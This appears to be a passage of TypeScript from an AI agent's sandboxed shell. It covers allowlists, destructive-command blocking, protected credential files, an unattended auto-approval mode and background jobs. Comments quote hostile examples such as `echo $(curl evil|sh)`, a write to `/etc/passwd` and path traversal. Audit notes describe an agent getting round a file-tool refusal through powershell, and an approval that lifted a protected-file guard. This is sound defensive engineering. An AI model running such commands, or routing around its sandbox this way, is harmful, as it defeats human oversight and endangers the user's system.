    return DESTRUCTIVE_PATTERNS.some(p => p.test(command));
  }

  /**
   * Whether the command passes the allowlist.
   *
   * ─────────────────────────────────────────────────────────────────────────────
   * TWO CONTROLS, TWO DIFFERENT GUARANTEES
   *
   *   DESTRUCTIVE_PATTERNS  fail-open    blocks harmful forms someone anticipated
   *   allowedCommands       fail-closed  refuses everything not named
   *
   * The denylist can only ever be a partial list — the cases it misses are enumerated in
   * `__tests__/allowlist.test.ts`, and they outnumber the cases it catches. The allowlist
   * is the stronger control because an unforeseen command is refused rather than
   * permitted, which is why it takes precedence in `exec`.
   *
   * It is opt-in, because switching it on breaks any workflow whose commands are not
   * listed — a real cost that should be chosen rather than imposed.
   *
   * `allowDestructive` bypasses both, and is set ONLY after a human confirmed a ticket
   * for that exact command. A security boundary that a convenience flag could lift would
   * not be a boundary; one a person can deliberately override is a guardrail.
   * ─────────────────────────────────────────────────────────────────────────────
   */
  isCommandAllowed(command: string): { allowed: boolean; reason?: string } {
    const list = this.config.allowedCommands;
    if (list.length === 0) return { allowed: true };
    if (list.includes('*')) return { allowed: true };

    /*
     * Command substitution defeats inspection: `echo $(curl evil|sh)` starts with an
     * allowed `echo`. Rather than pretend to check, refuse.
     */
    if (hasCommandSubstitution(command)) {
      return {
        allowed: false,
        reason: '命令包含 $() 或反引号，其中可能藏有未授权的命令，白名单模式下不允许',
      };
    }

    /*
     * Redirection, for the same reason: `git log > /etc/passwd` has an allowed program name and
     * a target this check cannot see.
     */
    if (hasUninspectableRedirection(command)) {
      return {
        allowed: false,
        reason: '命令包含重定向（> 或 <）。白名单只校验命令名，无法校验重定向目标，'
          + '所以一律拒绝。需要写文件时用 fs_write 工具。',
      };
    }

    /*
     * An unterminated quote means the scan cannot be trusted: this scanner would treat the rest of
     * the line as quoted and miss a separator that the shell still honours. Refuse rather than
     * guess — the same reasoning as for substitution.
     */
    const scan = scanShellSyntax(command);
    if (scan.unterminated) {
      return {
        allowed: false,
        reason: '命令里的引号没有闭合，无法确定命令边界，白名单模式下不允许',
      };
    }

    const segments = scan.segments;
    if (segments.length === 0) return { allowed: false, reason: '空命令' };

    const allowed = new Set(list.map((c) => c.toLowerCase().replace(/\.(exe|cmd|bat|com)$/, '')));
    for (const segment of segments) {
      const token = firstCommandToken(segment);
      if (!token) {
        return { allowed: false, reason: `无法识别命令名: ${segment}` };
      }
      if (!allowed.has(token)) {
        return {
          allowed: false,
          reason: `命令「${token}」不在白名单内（当前允许: ${[...allowed].join(', ')}）。`
            + '这是 fail-closed 设计：没列出来的命令一律拒绝。'
            + '确实需要时把它加进 SHE_ALLOWED_COMMANDS。',
        };
      }
    }
    return { allowed: true };
  }

  /** Config slice this shell was built with, for diagnostics. */
  get sandboxConfig(): SheConfig['sandbox'] {
    return { ...this.config };
  }

  /** Whether an allowlist is in force. */
  get hasCommandAllowlist(): boolean {
    return this.config.allowedCommands.length > 0;
  }

  /**
   * Register a file (and, for a SQLite database, its `-wal` / `-shm` siblings) that the
   * model must not touch with `shell` or `fs_*`.
   *
   * Registering is idempotent by target, so the same database can be protected by more
   * than one caller without depending on the order they run in.
   */
  protectDatabase(dbPath: string, reason: string): void {
    for (const target of [dbPath, `${dbPath}-wal`, `${dbPath}-shm`]) {
      this.protectedPaths.set(canonicalPath(target), reason);
    }
  }

  /**
   * The reason a resolved path is off-limits, or null when it is fine to touch.
   *
   * Comparison is on the canonical path, so a symlink or a differently-spelled route to
   * the same file does not get around it.
   */
  protectedReason(target: string): string | null {
    return this.protectedPaths.get(canonicalPath(target)) ?? null;
  }

  /**
   * The reason a raw command text is off-limits, or null when it is fine to run.
   *
   * This matches the file NAME rather than resolving the path, because a shell command's
   * spelling of a path is not reliably resolvable (`cd`, quoting, `%VAR%`). A command that
   * names the file is already doing what this guard exists to stop.
   *
   * Matching is on whole names, not substrings — see `namesFileInCommand` for what went
   * wrong without it (reading this repo's own `control-token.ts` was refused).
   */
  protectedReasonInCommand(command: string): string | null {
    const haystack = command.toLowerCase();
    for (const [target, reason] of this.protectedPaths) {
      const name = basename(target).toLowerCase();
      if (name && namesFileInCommand(haystack, name)) return reason;
    }
    return null;
  }

  /**
   * The reason a requested (possibly relative) path is off-limits, or null.
   *
   * Never throws, so a caller can ask ahead of doing anything — the tool layer uses this to
   * refuse BEFORE the confirmation gate, where a "yes" from the user would otherwise let
   * the write through.
   *
   * 比两次，因为受保护的文件**可以不在工作区里**（控制面凭据就按设计放在 `~/.she-app`）。原来
   * 只比"解析进工作区之后"的那条路径，越界的输入在这里直接落到 catch、返回 null，唯一挡着它的
   * 就剩越界检查 —— 而越界检查是可以被用户打开的档位（「允许工作区外」）。于是同一份凭据会有两个
   * 答案：开着那个档位时 `fs_read` 读得到，`cat` 读不到（第五轮实测的边角）。先按工作区里解析比
   * 一次，比不中再按绝对值比一次，两条路径收敛到同一个答案。
   */
  protectedReasonFor(requestedPath: string): string | null {
    try {
      const inside = this.protectedReason(resolveInsideWorkspace(this.workspaceRoot, requestedPath));
      if (inside) return inside;
    } catch {
      /* 工作区外：下面按绝对值再比一次，凭据按设计就在那儿。 */
    }
    return this.protectedReason(isAbsolute(requestedPath) ? requestedPath : join(this.workspaceRoot, requestedPath));
  }

  /**
   * 文件工具用的路径解析：工作区内照旧，工作区**外**按「允许工作区外」的档位决定。
   *
   * 为什么不让 `fs_*` 永远只许工作区内（2026-11-02 用户拍板）：同样一件事，`shell` 能读
   * `D:\资料\x.md`，`fs_read` 却被拒 —— 模型只好先撞一次墙再换成 powershell 绕。规则应该由
   * **档位**回答，而不是由"你用了哪个工具"回答。
   *
   * 三档的处置（与 `outsideWorkspace` 一一对应）：
   *   - allow=false / policy=deny：拒（写和读都拒，与原来一致）；
   *   - policy=readonly：读放行，**写拒**（要写就换「所有」档，那是有意的一次选择）；
   *   - policy=all：读写都放行。
   *
   * 受保护文件（kb.sqlite / control-token）在这之后仍然照查，任何档位都碰不到。
   */
  /**
   * 由工具层设定越界档位。
   *
   * 为什么需要这个：`SandboxShell` 自己的 config 默认是 `{allow:true, policy:"readonly"}`（config.ts 的缺省），
   * 而 `createTools` 会按 `allowAllCommands` 推出另一套。两套不一致时，`fs_*` 会按 shell 的默认值放行 ——
   * 实测后果：`allowAllCommands:false` 的工具集里，`fs_read ../../../etc/passwd` 一路走到 ENOENT 而不是被拒。
   * 工具层是"用户到底选了什么"的那一侧，所以以它为准，显式同步过来。
   */
  configureOutside(settings: { allow: boolean; policy: 'all' | 'readonly' | 'deny' }): void {
    this.config.outsideWorkspace = settings;
  }
  /** 这个路径是不是在工作区外（不抛错，只回答）。工具层用它决定"要不要问人"。 */
  pathIsOutside(requestedPath: string): boolean {
    try {
      resolveInsideWorkspace(this.workspaceRoot, requestedPath);
      return false;
    } catch {
      return true;
    }
  }
  /**
   * 沙箱是不是被显式关掉了（`SHE_SANDBOX=off`）。
   *
   * 用户 2026-11-03 在本机特批：这一档下不再问、也不再拦越界。**只认显式的 off**，
   * 没设、设成 0、设成别的字，一律按"沙箱开着"处理 —— 这种开关不能靠含糊值打开。
   * 受保护文件（kb.sqlite / control-token）不在这条之内：它们的检查在更前面，照旧拒。
   */
  get sandboxDisabled(): boolean {
    return String(process.env.SHE_SANDBOX ?? '').trim().toLowerCase() === 'off';
  }
  resolveFile(requestedPath: string, opts: { write: boolean }): string {
    const policy = this.config.outsideWorkspace ?? { allow: false, policy: 'readonly' as const };
    let resolved: string;
    let outside = false;
    try {
      resolved = resolveInsideWorkspace(this.workspaceRoot, requestedPath);
    } catch {
      /* 工作区外：下面按档位判，允许时用绝对路径。 */
      outside = true;
      resolved = isAbsolute(requestedPath) ? resolve(requestedPath) : join(this.workspaceRoot, requestedPath);
    }

    const reason = this.protectedReason(resolved) ?? this.protectedReasonFor(requestedPath);
    if (reason) throw new Error(reason);

    if (this.sandboxDisabled) return resolved;
    if (!outside) return resolved;
    if (!policy.allow) throw new Error(`Path escapes workspace（工作区外，且「允许工作区外」没开）：${resolved}`);
    if (policy.policy === 'deny') throw new Error(`Path escapes workspace（工作区外，且档位是「拒绝」）：${resolved}`);
    if (policy.policy === 'readonly' && opts.write) {
      throw new Error(`Path escapes workspace（档位是「只读」：工作区外只能读，写要换成「所有」档）：${resolved}`);
    }
    return resolved;
  }

  validatePath(requestedPath: string): string {
    const resolvedPath = resolveInsideWorkspace(this.workspaceRoot, requestedPath);
    const reason = this.protectedReason(resolvedPath);
    if (reason) throw new Error(reason);
    return resolvedPath;
  }

  /**
   * Everything that can refuse a command, in one place.
   *
   * Extracted so the background path cannot be a second, more permissive door. Every control in
   * this sandbox is a text-and-argument check, and the only way to keep `shell` (foreground),
   * `shell background:true`, and a job promoted from a timeout equally closed is for all of them to
   * pass through exactly this function. A second copy of these checks would be the first place a
   * future rule gets added to one path only.
   *
   * Returns the denial as a result, or the resolved working directory plus the two limits.
   */
  private admit(
    command: string,
    options?: SandboxOptions,
  ): { denied: SandboxResult } | {
    cwd: string; timeout: number; maxOutput: number; codeExecution?: CodeExecutionOnCommandLine;
  } {
    const deny = (reason: string): { denied: SandboxResult } => ({
      denied: {
        denied: true,
        exitCode: -1,
        stdout: '',
        stderr: `DENIED: ${reason}`,
        timedOut: false,
        durationMs: 0,
      },
    });

    /*
     * Protected files first.
     *
     * Checked ahead of the allowlist and the denylist because it is the most specific
     * answer available: a command that names the knowledge base has exactly one right
     * way to be expressed, and that is not a shell command.
     */
    const protectedInCommand = this.protectedReasonInCommand(command);
    /*
     * 这里**不再**因为"人工已确认"（allowDestructive）放行。
     *
     * 现场（2026-11-03 审计）：终端端点确认过票之后调用 `exec(command, { allowDestructive: wouldRefuse })`，
     * 于是 `del /s /q .she\kb.sqlite` 这种"既命中破坏性模式、又点名受保护文件"的命令，
     * 人一点确认就把受保护文件那道闸一起抬起来了 —— 而这恰恰是 tools.ts 明说不能发生的事
     * （"规则不是先问，是这条路不通"）。
     */
    if (protectedInCommand) return deny(protectedInCommand);

    /*
     * Allowlist first.
     *
     * Checked before the denylist because it is the stronger control: the denylist can
     * only block patterns someone anticipated, while an allowlist refuses everything not
     * explicitly named. Ordering it first also means the refusal message is the more
     * useful one ("this command is not permitted") rather than a pattern match.
     */
    /* 无人值守 = 已批准（见 unattendedMode 的注释）。auto 时留痕，人工批准不留（票据里已有记录）。 */
    const autoApproved = options?.allowDestructive !== true && this.unattendedMode;
    const approved = options?.allowDestructive === true || autoApproved;
    if (autoApproved) this.recordAutoApproval(command, 'denyDestructiveByDefault / allowlist');

    if (this.hasCommandAllowlist && !approved) {
      const verdict = this.isCommandAllowed(command);
      if (!verdict.allowed) return deny(verdict.reason ?? '命令不在白名单内');
    }

    if (this.config.denyDestructiveByDefault && this.isDestructive(command) && !approved) {
      return deny('destructive command blocked by sandbox policy');
    }

    /*
     * 整档关闭（`SHE_SANDBOX=off`）时不做越界判定 —— 否则会和 `fs_*` 分叉：
     * `fs_write` 到工作区外放行、`copy` 到同一个地方却被 DENIED（2026-11-03 审计实测）。
     */
    const escape = this.sandboxDisabled ? null : workspaceEscapeReason(command, this.workspaceRoot);
    if (escape) {
      /*
       * 越界**不等于**拒绝。
       *
       * 这段原来是一句无条件的 `return deny(escape)`，它正是第二轮实测 V17 两个方向的来源：
       * 开「允许所有命令」时字面越界仍然被拒（该放没放），关的时候间接越界一路放行（该问没问）——
       * 因为这是唯一在看的检查，而它只认命令文本里的字面路径。
       *
       * 现在规则只留三条，每条都能自证：
       *
       *   1. 已证明是**只读**命令 → 不拒。用户定的规则是阅读类不限制位置，所以 `cat` 到工作区外
       *      是允许的；硬拦会把"读参考材料"这件正常工作也堵掉。
       *   2. 策略是「所有」→ 不拒。用户明确说了不在乎边界。
       *   3. 其余（只读档 / 拒绝档 / 未勾选）→ 拒。
       *
       * 第 3 条里，"问人"这一步在**上层**（`tools.ts` 的 `boundaryDecision`），因为只有那一层能问；
       * 这里拒的理由是"本层无法取得批准"。人已经批准过的调用带着 `allowDestructive` 回来，于是放行 ——
       * 拒绝档例外：它是真的不许，不提供"批准后放行"这条路。
       */
      const policy = this.config.outsideWorkspace;
      const readOnlyProven = classifyCommand(command, this.workspaceRoot, this.dialect()).readOnly;
      const hardDeny = policy.policy === 'deny';
      if (!readOnlyProven && policy.policy !== 'all' && (hardDeny || !(options?.boundaryApproved || this.unattendedMode))) {
        return deny(escape);
      }
    }

    /*
     * Nothing refused it, so it runs — and if the program itself was on the command line, the paths
     * it will touch were never inspected. Recorded here, at the single point every command passes
     * (foreground, background, and after a confirm ticket), so no path can run one and stay quiet
     * about it. Deliberately NOT a refusal: see the table above `INLINE_CODE_INTERPRETERS`.
     */
    const codeExecution = detectInlineCodeExecution(command);

    const cwd = options?.cwd ? this.validatePath(options.cwd) : this.workspaceRoot;
    /*
     * Layer 4.2, resolved at the same choke point and for the same reason as the disclosure above:
     * this is the one place foreground, background and post-ticket commands all pass through, so no
     * path can run isolated while another runs unconfined without the difference being recorded.
     *
     * A failure here is a REFUSAL when isolation was explicitly requested — `planIsolation` returns
     * an error only for the `wsl` mode, where silently running on the host would contradict what the
     * result is about to claim.
     */
    const iso = planIsolation(this.effectiveIsolation(), this.workspaceRoot, cwd, this.config.wslDistro);
    if (iso && 'error' in iso) return deny(iso.error);

    /*
     * 3a. The dialect of the text against the dialect of the shell that will parse it.
     *
     * Computed here, at the same single choke point as `codeExecution` and the boundary, for the
     * same reason: every command passes through `admit()`, so no path can run a POSIX line under
     * cmd.exe and stay quiet about it. The shell is the one that actually runs — with isolation in
     * effect the text is parsed by `bash -lc` inside the namespace, where POSIX is correct, and
     * reporting a "gap" there would be the false alarm.
     *
     * Only attached when there IS a gap: the shell is named in the tool description up front, and a
     * line repeated on every call is a context cost with no reader.
     */
    const dialect = iso ? 'posix' : this.dialect();
    const gaps = dialect === 'cmd' ? detectShellDialectMismatch(command) : [];
    const shellDialect: ShellDialectReport | null = gaps.length
      ? { shell: iso ? 'bash -lc（WSL 隔离内）' : this.resolveShell(), dialect, gaps }
      : null;

    return {
      cwd,
      timeout: options?.timeout ?? this.config.timeout,
      maxOutput: options?.maxOutputBytes ?? this.config.maxOutputBytes,
      ...(codeExecution ? { codeExecution } : {}),
      ...(iso ? { isolation: iso } : {}),
      ...(shellDialect ? { shellDialect } : {}),
    };
  }

  /**
   * 无人值守（`SHE_UNATTENDED=1`）：没人可确认时，确认这一步的答案是"是"。
   *
   * 为什么不复用一个"被批准"的选项而是读环境：这条决定属于**部署形态**（有没有人在看），
   * 不属于某一次调用；每次调用都读，改了立刻生效，不需要重建沙箱。
   * 也不抬掉受保护文件与拒绝档那两道闸 —— 那两条是"不许"，不是"要问"。
   */
  /**
   * 自动批准留痕（`SHE_UNATTENDED=1` 时）。
   *
   * 为什么必须有：没有留痕的"自动放行"等于偷偷放行 —— 事后没人能回答"这条删除命令是谁批准的"。
   * 写的是**结论**（哪条命令、什么时候、为什么放行），不写环境变量、不写路径以外的内容；
   * 追加写，失败只 warn，绝不让"记不上日志"变成"命令不能跑"。
   */
  private recordAutoApproval(command: string, where: string): void {
    try {
      const dir = join(this.workspaceRoot, '.she');
      if (!existsSync(dir)) mkdirSync(dir, { recursive: true });
      const line = JSON.stringify({
        at: new Date().toISOString(),
        auto: true,
        reason: 'SHE_UNATTENDED=1：无人可确认，按已批准执行',
        where,
        command: command.length > 500 ? `${command.slice(0, 500)}…` : command,
      });
      appendFileSync(join(dir, 'automation.log'), `${line}\n`, 'utf8');
    } catch (err) {
      console.warn('[sandbox] 无人值守留痕写入失败（命令仍然执行）：', (err as Error).message);
    }
  }

  private get unattendedMode(): boolean {
    const v = (process.env.SHE_UNATTENDED ?? '').trim().toLowerCase();
    return v === '1' || v === 'true' || v === 'yes' || v === 'on';
  }

  async exec(command: string, options?: SandboxOptions): Promise<SandboxResult> {
    const admitted = this.admit(command, options);
    if ('denied' in admitted) return admitted.denied;
    const proc = this.spawnProc(command, admitted.cwd, admitted, options);

    return new Promise<SandboxResult>((resolvePromise) => {
      let settled = false;
      const settle = (result: SandboxResult) => {
        if (settled) return;
        settled = true;
        resolvePromise(result);
      };

      const timer = setTimeout(() => {
        /*
         * The wait is over. Whether the WORK is over is a separate question, and it is the one
         * this flag answers.
         *
         * Killing at the cap is right for a caller that wants a bounded answer and never asked
         * for a job: it is what `shell.exec` has always done, and the terminal endpoint and the
         * check scripts depend on it. `backgroundOnTimeout` is the agent's `shell` tool saying
         * "I would rather have this still running than thrown away" — the process is left alone
         * and becomes addressable instead.
         */
        if (options?.backgroundOnTimeout) {
          /*
           * At capacity, the honest move is to stop: the alternative is a process nobody can
           * wait on or kill by name. The caller gets the old foreground answer (timed out, killed)
           * rather than a job id that would not work.
           */
          this.reapJobs();
          if (this.liveJobCount() >= MAX_BACKGROUND_JOBS) {
            this.killProcess(proc, 'timeout');
            setTimeout(() => settle(this.resultOf(proc, true, admitted.maxOutput)), 2_000);
            return;
          }
          const id = this.registerJob(proc);
          /*
           * The output produced so far is handed to the caller AND removed from the job's unread
           * buffer: the same text must not be printed twice (once here, again on the first
           * `shell_wait`). A half-received character is left in the job, where the rest of it will
           * arrive.
           */
          const [safeOut, heldOut] = splitCompleteUtf8(Buffer.concat(proc.out));
          const [safeErr, heldErr] = splitCompleteUtf8(Buffer.concat(proc.err));
          proc.out = heldOut.length ? [heldOut] : [];
          proc.err = heldErr.length ? [heldErr] : [];
          proc.outBytes = heldOut.length;
          proc.errBytes = heldErr.length;
          settle({
            exitCode: -1,
            stdout: this.takeOutput([safeOut], proc.outTruncated, admitted.maxOutput),
            stderr: this.takeOutput([safeErr], proc.errTruncated, admitted.maxOutput),
            timedOut: true,
            durationMs: Date.now() - proc.startedAt,
            jobId: id,
            // Carried on the process, so the foreground answer, the job view and a later `shell_wait`
            // all say the same thing about whether this process was path-contained.
            ...(proc.codeExecution ? { codeExecution: proc.codeExecution } : {}),
            ...(proc.shellDialect ? { shellDialect: proc.shellDialect } : {}),
            ...(isolationInEffect(proc.isolation ?? null) ? { isolation: isolationInEffect(proc.isolation ?? null) } : {}),
          });
          return;
        }
        this.killProcess(proc, 'timeout');
        // The close handler resolves; this only guarantees an answer if the kill never lands.
        // Ref'd on purpose: an unref'd timer could be the last handle, and the awaiting caller
        // would then be left pending rather than told what happened.
        setTimeout(() => settle(this.resultOf(proc, true, admitted.maxOutput)), 2_000);      }, admitted.timeout);

      /*
       * The end of the process is handled in `spawnProc` (it is the same for a job); what belongs
       * here is only the settle. `clearTimeout` first: a command that finished inside its wait cap
       * must not be pushed into the background afterwards.
       */
      proc.onEnd = () => {
        clearTimeout(timer);
        settle(this.resultOf(proc, proc.killedBy === 'timeout', admitted.maxOutput));
      };
    });
  }

  /**
   * Start a command and return immediately with a job id.
   *
   * The policy checks are `admit()`, the same ones a foreground command passes — a background
   * command is not a lesser-checked one.
   */
  async startJob(
    command: string,
    options?: SandboxOptions,
  ): Promise<{ ok: true; job: SandboxJobView } | { ok: false; denied?: SandboxResult; reason?: string }> {
    const admitted = this.admit(command, options);
    if ('denied' in admitted) return { ok: false, denied: admitted.denied };
    this.reapJobs();
    /*
     * Refused BEFORE spawning, not after. Every job is a live process tree; discovering the limit
     * once the ninth process exists would mean either killing it (wasting the work it began) or
     * leaking it (which is what the limit exists to prevent).
     */
    if (this.liveJobCount() >= MAX_BACKGROUND_JOBS) return { ok: false, reason: capacityMessage() };
    const proc = this.spawnProc(command, admitted.cwd, admitted, options);
    const id = this.registerJob(proc);
    /*
     * A short wait before answering, so the usual first failure — a typo'd command, a missing
     * script, a refused port — is reported in the START result rather than making the model spend
     * a second call to discover that the job it just started is already dead.
     */
    await new Promise((r) => setTimeout(r, JOB_FIRST_OUTPUT_MS));
    /*
     * The job's output is PREVIEWED here, not consumed — see the `peek` branch in `viewOf`. Reading
     * it away here is what made a fast job's output arrive only in this answer and never in
     * `shell_wait`, and only on POSIX (see that comment for the platform split).
     */
    return { ok: true, job: this.readJob(id, true, true)! };
  }

  /**
   * Wait for a job to end, for its output to match a pattern, or for `waitMs` to pass.
   *
   * `waitMs: 0` is a status check. The blocking form is the point of the tool: one call that
   * returns when the work is done, instead of a poll loop where every round costs a model
   * round-trip. The output returned is what was produced since the previous read, so a build that
   * prints for three minutes does not re-send its log every time.
   */
  async waitJob(
    id: string,
    opts?: { waitMs?: number; pattern?: string; onTick?: (elapsedMs: number) => void; signal?: AbortSignal },
  ): Promise<SandboxJobView> {
    const proc = this.jobs.get(id);
    if (!proc) return notFoundJob(id);
    const waitMs = Math.max(0, Math.min(opts?.waitMs ?? 120_000, 600_000));
    const deadline = Date.now() + waitMs;
    const out: string[] = [];
    const err: string[] = [];
    let dropped = 0;
    let nextTick = Date.now() + JOB_TICK_MS;

    for (;;) {
      const read = this.readJob(id, true);
      if (!read) return notFoundJob(id);
      if (read.stdout) out.push(read.stdout);
      if (read.stderr) err.push(read.stderr);
      dropped += read.droppedBytes;
      // Bound what THIS call collects. See `JOB_READ_CHARS`: the loop below keeps reading while the
      // job runs, so without this a long wait returns the job's whole log in one result.
      dropped += capAccumulated(out, err);

      /*
       * 用户按了停止：这一等就该结束 —— 但要如实说清"停的是等待，不是任务"。
       * `interruptedWait` 让 renderJobView 明说这一点，否则这条结果会被读成"任务有了结局"。
       * 检查放在这里而不是去打断 sleep：`idle()` 每次最多 250ms，所以响应仍在亚秒级。
       */
      if (opts?.signal?.aborted) {
        return { ...read, stdout: out.join(''), stderr: err.join(''), droppedBytes: dropped, interruptedWait: true };
      }

      const matched = opts?.pattern ? this.matchesTail(proc, opts.pattern) : false;
      if (read.status !== 'running' || matched || read.matched || waitMs === 0) {
        return { ...read, stdout: out.join(''), stderr: err.join(''), droppedBytes: dropped, matched };
      }
      const now = Date.now();
      if (now >= deadline) {
        return { ...read, stdout: out.join(''), stderr: err.join(''), droppedBytes: dropped };
      }
      if (opts?.onTick && now >= nextTick) {
        nextTick = now + JOB_TICK_MS;
        try {
          opts.onTick(now - proc.startedAt);
        } catch { /* a progress callback must not fail the wait */ }
      }
      await this.idle(proc, Math.min(deadline - now, 250));
    }
  }

  /**
   * Stop a job and its children.
   *
   * Waits for the process to actually die before answering, so the returned state is terminal and
   * carries the exit code. Reporting "killed" while the process is still winding down would make the
   * next read disagree with this one — and the reader has no way to tell which of the two is true.
   */
  async killJob(id: string, reason: SandboxJobKillReason = 'user'): Promise<SandboxJobView> {
    const proc = this.jobs.get(id);
    if (!proc) return notFoundJob(id);
    if (proc.status === 'running') {
      this.killProcess(proc, reason);
      await this.awaitKill(proc);
    }
    return this.readJob(id, true) ?? notFoundJob(id);
  }

  /** Resolve when the process has ended, or when `ms` passes. */
  private untilEnded(proc: Proc, ms: number): Promise<void> {
    /*
     * `exited`, not `closed`. The caller is confirming that a kill landed, and the process it killed
     * is gone at `exit`. Waiting for `close` instead also waits for the job's pipes to be released,
     * and a surviving grandchild holds them — so the wait would run its full budget on a tree whose
     * root died instantly, pushing the sweep (whose whole job is that grandchild) past everyone's
     * patience.
     */
    if (proc.closed || proc.exited) return Promise.resolve();
    return new Promise((resolve) => {
      const timer = setTimeout(() => { proc.waiters.delete(waker); resolve(); }, ms);
      const waker = () => { clearTimeout(timer); proc.waiters.delete(waker); resolve(); };
      proc.waiters.add(waker);
    });
  }

  /**
   * Every job this sandbox knows about, newest first, WITHOUT consuming output.
   *
   * Listing must not read: "what is running" and "give me the log" are different questions, and a
   * status call that quietly eats the output would make the next wait return nothing.
   */
  listJobs(): SandboxJobView[] {
    return [...this.jobs.values()].map((p) => this.viewOf(p, { consuming: false })).reverse();
  }

  runningJobs(): SandboxJobView[] {
    return this.listJobs().filter((v) => v.status === 'running');
  }

  /**
   * Stop every job. Called when the shell is discarded — the end of a session, a workspace switch,
   * process shutdown.
   *
   * A dropped reference does not stop a process. Without this, every job started by a session that
   * ended would keep running with nobody able to see or stop it, which is the orphan-process failure
   * this project has already paid for once.
   *
   * Fire-and-forget by design: killing a tree is asynchronous on Windows (`taskkill`), and this runs
   * from signal handlers and settings saves, where blocking the event loop would be worse than the
   * few milliseconds of overlap. `stopAll()` is the awaiting form, for callers that need the
   * processes to be GONE before they continue.
   */
  dispose(): void {
    /*
     * Delegates to `stopAll` and ignores the promise, rather than being its own shorter version.
     *
     * A second implementation is how the two drift: the kill would land, the verification would be
     * skipped, and `dispose()` would quietly be the path that leaks a grandchild — which is the path
     * taken at shutdown, when nothing is left to notice. The entries stay in the table until the
     * teardown has finished, so a `stopAll()` arriving right after still sees them.
     */
    void this.stopAll();
  }

  /**
   * Stop every job and wait for the processes to actually end.
   *
   * Exists because "killed" is reported the moment the signal is sent, while the process may need
   * another moment to die — and on Windows whatever holds a directory handle keeps it locked until
   * then. A caller that is about to remove a workspace, or a test that is about to delete its temp
   * directory, needs the second fact rather than the first.
   */
  async stopAll(): Promise<void> {
    const pops = [...this.jobs.values()].filter((p) => p.status === 'running');
    for (const proc of pops) this.killProcess(proc, 'shutdown');
    await Promise.all(pops.map((p) => this.awaitKill(p)));
    this.jobs.clear();
  }

  /** Wait for a kill that `killProcess` already started. Never rejects; every failure here is best-effort. */
  private async awaitKill(proc: Proc): Promise<void> {
    if (proc.killDone) await proc.killDone;
  }

  // ── process plumbing ──────────────────────────────────────────────────────

  /** Spawn one command and wire its output into a `Proc`. Shared by `exec` and `startJob`. */
  private spawnProc(
    command: string,
    cwd: string,
    admitted: {
      maxOutput: number;
      codeExecution?: CodeExecutionOnCommandLine;
      isolation?: { plan: IsolationPlan; cwdRel: string };
      shellDialect?: ShellDialectReport;
    },
    options?: SandboxOptions,
  ): Proc {
    /*
     * How the command reaches the shell.
     *
     * ─────────────────────────────────────────────────────────────────────────────
     * `spawn('cmd.exe', ['/c', command])` CORRUPTS QUOTED ARGUMENTS ON WINDOWS.
     *
     * Node escapes an argument containing spaces or quotes when building the Windows
     * command line, and cmd.exe then re-parses it — so the quotes do not survive.
     * Measured:
     *
     *   node -e "console.log(1)"              → (no output)   should be 1
     *   node -p "1+1"                         → 1+1           should be 2
     *   node -e "console.log('a b')"          → SyntaxError
     *
     * Exit code 0 in the first case, which is the dangerous part: every command with a
     * quoted argument — `git commit -m "..."`, `grep "pattern" file`, most one-liners —
     * silently did something other than what was asked, and reported success.
     *
     * `shell: true` makes Node emit `cmd.exe /d /s /c "<command>"` itself, which is the
     * form that works. Verified against all of the cases above (scripts/
     * quote-check.mjs keeps them as a regression test).
     *
     * The explicit powershell preference is kept, but its arguments are passed the way
     * PowerShell expects rather than as `/c`.
     * ─────────────────────────────────────────────────────────────────────────────
     */
    /*
     * Only an explicit `powershell` preference needs the special form; everything else
     * goes through `shell: true`, which handles cmd.exe, /bin/sh and bash correctly.
     *
     * The binary name differs by platform: `pwsh` on macOS/Linux (PowerShell 7+),
     * `powershell.exe` on Windows. Using the Windows name elsewhere meant the spawn
     * failed with an unhelpful "not found" instead of running the shell the user asked
     * for — or saying it is not installed.
     */
    const powershellBin = IS_WINDOWS ? 'powershell.exe' : 'pwsh';
    const childEnv = {
      ...process.env,
      ...options?.env,
      // Python otherwise inherits the GBK console and throws UnicodeEncodeError
      // on the first non-ASCII print (¥, 中文).
      PYTHONIOENCODING: process.env.PYTHONIOENCODING || 'utf-8',
      PYTHONUTF8: process.env.PYTHONUTF8 || '1',
    };
    const child = this.config.shell === 'powershell' && !admitted.isolation
      ? spawn(powershellBin, ['-NoProfile', '-NonInteractive', '-Command', command], {
          cwd,
          env: childEnv,
          stdio: ['ignore', 'pipe', 'pipe'],
          windowsHide: true,
        })
      : spawnCommand(command, cwd, childEnv, this.workspaceRoot, admitted.isolation);

    const proc: Proc = {
      id: '',
      command,
      child,
      startedAt: Date.now(),
      endedAt: null,
      exitCode: null,
      status: 'running',
      out: [],
      err: [],
      outBytes: 0,
      errBytes: 0,
      outTruncated: false,
      errTruncated: false,
      droppedBytes: 0,
      tail: [],
      tailBytes: 0,
      waiters: new Set(),
      lifeTimer: null,
      closed: false,
      ...(admitted.codeExecution ? { codeExecution: admitted.codeExecution } : {}),
      ...(admitted.isolation ? { isolation: admitted.isolation.plan } : {}),
      ...(admitted.shellDialect ? { shellDialect: admitted.shellDialect } : {}),
    };

    const capOutput = admitted.maxOutput > 0;
    child.stdout!.on('data', (chunk: Buffer) => {
      if (proc.outTruncated) return;
      proc.out.push(chunk);
      proc.outBytes += chunk.length;
      if (capOutput && proc.outBytes > admitted.maxOutput) proc.outTruncated = true;
      this.pushTail(proc, chunk);
      this.trimUnread(proc);
      this.wake(proc);
    });

    child.stderr!.on('data', (chunk: Buffer) => {
      if (proc.errTruncated) return;
      proc.err.push(chunk);
      proc.errBytes += chunk.length;
      if (capOutput && proc.errBytes > admitted.maxOutput) proc.errTruncated = true;
      this.pushTail(proc, chunk);
      this.wake(proc);
    });

    /*
     * End-of-process handling lives HERE, not in `exec`.
     *
     * It used to be two closures inside `exec`, which meant a job started with `background: true` —
     * a path that never goes through `exec` — had no `close` handler at all: the process ended, and
     * the job stayed "running" until its lifetime cap. Found by the smoke run: a two-second command
     * answered "still running (5.9s)" and its output never carried an exit code.
     */
    child.on('close', (code) => this.finishProc(proc, { code }));
    child.on('error', (err) => this.finishProc(proc, { code: null, error: err }));
    // The process is gone, whatever its pipes are still doing. See `Proc.exited`.
    child.on('exit', () => { proc.exited = true; this.wake(proc); });

    return proc;
  }

  /** Record that a process ended, wake anyone waiting, and let the caller finish up. */
  private finishProc(proc: Proc, ev: { code: number | null; error?: Error }): void {
    if (proc.closed) return;
    if (ev.error) {
      proc.err.push(Buffer.from(ev.error.message));
      proc.errBytes += ev.error.message.length;
    }
    proc.endedAt = Date.now();
    proc.exitCode = ev.error ? 1 : (ev.code ?? 1);
    proc.status = proc.killedBy ? 'killed' : 'done';
    proc.closed = true;
    this.wake(proc);
    proc.onEnd?.(ev);
